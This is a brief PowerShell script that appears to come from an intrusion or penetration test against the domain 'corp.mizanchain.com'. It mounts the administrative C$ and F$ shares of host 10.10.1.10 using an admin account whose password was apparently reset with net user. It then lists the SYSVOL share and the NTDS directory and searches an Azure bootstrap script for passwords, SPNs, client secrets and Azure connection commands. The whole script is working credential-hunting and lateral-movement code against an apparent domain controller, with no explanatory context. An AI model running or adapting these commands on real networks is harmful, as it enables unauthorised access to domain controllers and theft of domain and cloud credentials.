$ErrorActionPreference='Continue'
net use Z: \\10.10.1.10\C$ /user:corp.mizanchain.com\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1 | Out-Null
"=== F$"
net use F: \\10.10.1.10\F$ /user:corp.mizanchain.com\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1 | Out-String
"froot:"; (Get-ChildItem F:\ -Force -ErrorAction Continue 2>&1 | Select -First 10 | Out-String)
"=== F_SYSVOL"
(Get-ChildItem 'F:\SYSVOL\sysvol\corp.mizanchain.com' -Force -ErrorAction Continue 2>&1 | Out-String)
"=== F_NTDS"; (Get-ChildItem 'F:\NTDS' -Force -ErrorAction SilentlyContinue | Select Name,Length | Out-String)
"=== BOOT_LINES"
$lines = Get-Content 'Z:\AzureData\bootstrap.ps1'
"total=" + $lines.Count
"=== MATCH"
$lines | Select-String -Pattern 'New-ADUser|ConvertTo-SecureString|Password|passwd|cloudadmin|admin@|Setspn|SPN|Subscription|Connect-Az|New-Az|AzAccount|ClientSecret|client_secret|Register|DomainMode|Install-ADDS' | Select -First 80 | % { "$($_.LineNumber): $($_.Line.Trim())" }